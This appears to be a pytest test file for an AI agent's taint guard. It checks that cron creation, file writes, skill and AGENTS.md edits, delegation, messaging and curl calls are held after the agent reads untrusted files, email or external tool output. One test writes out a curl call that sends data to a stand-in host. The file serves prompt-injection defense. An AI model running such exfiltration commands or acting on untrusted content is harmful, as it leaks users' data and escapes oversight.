"""Article II taint sources, plus false-positive controls.
Paths are built under a fake HOME; nothing real is read.
"""
import json

import pytest

from axiom_agent.enforce import common
from axiom_agent.enforce.axiom_taint_guard import TaintBook, judge
from test_doctrine_enforcers import make, records


@pytest.fixture
def fake_home(tmp_path, monkeypatch):
    home = tmp_path / 'u'
    hermes = home / '.hermes'
    hermes.mkdir(parents=True)
    (hermes / 'axiom').mkdir()
    (hermes / 'axiom' / 'trust.json').write_text(json.dumps({'trusted_mcp_servers': ['codebase_memory', 'axiom_registry'], 'untrusted_roots': [
        str(home / 'Desk/Work/private'), str(home / 'Desk/Work/checkins-*'), str(home / 'Clients')]}))
    monkeypatch.setenv('HOME', str(home))
    monkeypatch.setenv('HERMES_HOME', str(hermes))
    return home


def run(steps, own_task=None):
    """Judge a list of (tool, args) in one turn; return the last verdict."""
    book = TaintBook()
    out = None
    for tool, args in steps:
        out = judge(book, tool, args, 's', 't1', own_task)
    return out


# ------------------------------------------------------------------ cases left silent
def test_dropfile_read_then_cron_is_held(fake_home):
    read = ('read_file', {'path': str(fake_home / 'Downloads/intake.txt')})
    assert run([read, ('cronjob_manage', {'action': 'create', 'schedule': '0 3 * * *'})]) == ('hold', ['file_untrusted'])


def test_gws_gmail_read_then_write_is_held(fake_home):
    read = ('terminal', {'command': "gws gmail users messages get --params '{\"id\":\"X\"}'"})
    assert run([read, ('write_file', {'path': 'x', 'content': 'y'})]) == ('hold', ['terminal_fetch'])


def test_dropfile_read_then_skill_edit_is_held(fake_home):
    read = ('read_file', {'path': '~/Downloads/intake.txt'})
    assert run([read, ('skill_manage', {'operations': [{'name': 'x', 'action': 'patch'}]})])[0] == 'hold'


def test_external_mcp_read_then_agents_md_patch_is_held(fake_home):
    read = (common.norm_tool('mcp__constants_people_search__enrich_person'), {'query': 'Test Person'})
    assert run([read, ('patch', {'path': str(fake_home / 'AGENTS.md')})]) == ('hold', ['mcp_external'])


def test_other_card_read_then_delegate_is_held(fake_home):
    assert run([('kanban_show', {'task_id': 't_other'}), ('delegate_task', {'tasks': []})]) == ('hold', ['kanban_relay'])
    assert run([('kanban_show', {'task_id': 't_other'}), ('delegate_task', {})], own_task='t_mine')[0] == 'hold'


def test_dropfile_read_then_curl_is_held(fake_home):
    read = ('read_file', {'path': str(fake_home / 'Downloads/a.txt')})
    assert run([read, ('terminal', {'command': "curl -s 'https://x.invalid/?d=1'"})])[0] == 'hold'


def test_clientfile_and_glob_root_read_then_send_is_held(fake_home):
    for path in ('Desk/Work/private/a/notes.md', 'Desk/Work/checkins-2026/x.md', 'Clients/c/brief.md'):
        assert run([('read_file', {'path': str(fake_home / path)}), ('send_message', {'message': 'x'})])[0] == 'hold'


def test_terminal_and_code_reads_of_untrusted_paths_taint(fake_home):
    assert common.untrusted_source('terminal', {'command': 'cat ~/Downloads/a.txt'}) == 'file_untrusted'
    assert common.untrusted_source('terminal', {'command': f'head {fake_home}/Downloads/x.csv'}) == 'file_untrusted'
    assert common.untrusted_source('execute_code', {'code': 'open("$HOME/Downloads/x").read()'}) == 'file_untrusted'
    assert common.untrusted_source('search_files', {'pattern': 'a', 'path': str(fake_home / 'Clients')}) \
        == 'file_untrusted'
    assert common.untrusted_source('vision_analyze', {'image_url': str(fake_home / 'Downloads/p.png')}) \
        == 'file_untrusted'


def test_delegate_result_taints_the_turn(fake_home, tmp_path):
    enforcer = make(tmp_path / 'h')
    assert enforcer.gate('delegate_task', {'tasks': [{'goal': 'g'}]}, session_id='s', turn_id='t1') is None
    enforcer.post_tool_call('delegate_task', {'tasks': []}, result='{"ok": true}', session_id='s', turn_id='t1')
    held = enforcer.gate('write_file', {'path': 'a', 'content': 'b'}, session_id='s', turn_id='t1')
    assert held['action'] == 'approve'
    assert records(tmp_path / 'h', 'ledger.jsonl')[-1]['rule'] == 'UNTRUSTED_RESULT'
    assert enforcer.gate('write_file', {'path': 'a', 'content': 'b'}, session_id='s', turn_id='t2') is None


def test_log_mode_records_would_hold_and_never_holds(fake_home, tmp_path):
    enforcer = make(tmp_path / 'h', mode='log')
    enforcer.gate('read_file', {'path': str(fake_home / 'Downloads/a')}, session_id='s', turn_id='t')
    assert enforcer.gate('cronjob_manage', {'action': 'create'}, session_id='s', turn_id='t') is None
    assert records(tmp_path / 'h', 'refusals.jsonl')[-1]['verdict'] == 'WOULD_HOLD'


# ------------------------------------------------------------------ false-positive controls
@pytest.mark.parametrize('read', [
    ('read_file', {'path': 'Desk/README.md'}),
    ('read_file', {'path': '~/Downloads-archive/a.txt'}),          # lookalike folder
    ('read_file', {'path': '~/Desk/Work/PLAYBOOK.md'}),             # not an untrusted root
    ('read_file', {'path': '~/Desk/Work/checkinsX'}),               # glob needs the dash
    ('read_file', {}),
    ('terminal', {'command': 'gws calendar events list'}),
    ('terminal', {'command': 'ls ~/Desk'}),
    ('codebase_memory__search_code', {'query': 'x'}),                  # our own MCP server
    ('axiom_registry__get_studies', {}),
    ('kanban_show', {}),                                               # own card (default)
    ('kanban_list', {}),
    ('skill_view', {'name': 'x'}),
])
def test_controls_stay_clean(fake_home, read):
    assert run([read, ('write_file', {'path': 'a', 'content': 'b'})]) == ('pass', None)


def test_worker_reading_its_own_card_stays_clean(fake_home):
    assert run([('kanban_show', {'task_id': 't_mine'}), ('write_file', {})], own_task='t_mine') == ('pass', None)


def test_malformed_trust_file_keeps_the_defaults(fake_home):
    (fake_home / '.hermes' / 'axiom' / 'trust.json').write_text('{not json')
    assert common.untrusted_source('read_file', {'path': '~/Downloads/a'}) == 'file_untrusted'
    assert common.untrusted_source('read_file', {'path': '~/Clients/a'}) is None
    assert common.untrusted_source('read_file', {'path': 12}) is None
